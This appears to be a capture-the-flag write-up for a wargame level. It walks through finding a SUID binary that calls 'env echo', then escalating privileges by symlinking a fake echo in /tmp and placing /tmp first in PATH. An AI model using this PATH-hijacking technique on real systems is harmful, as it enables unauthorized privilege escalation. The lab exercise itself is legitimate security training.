## 🧩 Solution

### 1️⃣ List files in the home directory

Start by listing the files:

```bash
ls -l
```

You should see something like:

```
-rwsr-sr-x 1 flag03 level03 8627 Mar  5  2016 level03
```

This binary:

* Is **owned by `flag03`**
* Has the **SUID bit set** (`rws`)
* Executes with **`flag03`’s privileges** when run

This makes it a potential privilege escalation target.


### 2️⃣ Transfer the binary to your host machine

Copy the file using `scp`:

```bash
scp -P 4242 level03@<vm-ip>:~/level03 .
```

This allows you to analyze it locally.


### 3️⃣ Analyze the binary (Ghidra / strings)

After opening the binary in Ghidra (or inspecting it with `strings`), you’ll find it executes:

```c
system("/usr/bin/env echo Exploit me");
```

Important observation:

* It uses `/usr/bin/env`
* `env` searches for `echo` in the current `$PATH`
* The first `echo` found in `$PATH` will be executed

This opens the door for a **PATH hijacking attack**.


### 4️⃣ Create a malicious `echo`

Create a fake `echo` that actually runs `getflag`:

```bash
ln -s /bin/getflag /tmp/echo
```

This creates a symbolic link named `echo` pointing to `/bin/getflag`.


### 5️⃣ Modify your `PATH`

Make sure `/tmp` is searched first:

```bash
export PATH=/tmp:$PATH
```

Now, when `/usr/bin/env` searches for `echo`, it will find `/tmp/echo`.


### 6️⃣ Execute the vulnerable binary

Run the SUID program:

```bash
./level03
```

Because of the modified `PATH`, this effectively executes:

```
/bin/getflag
```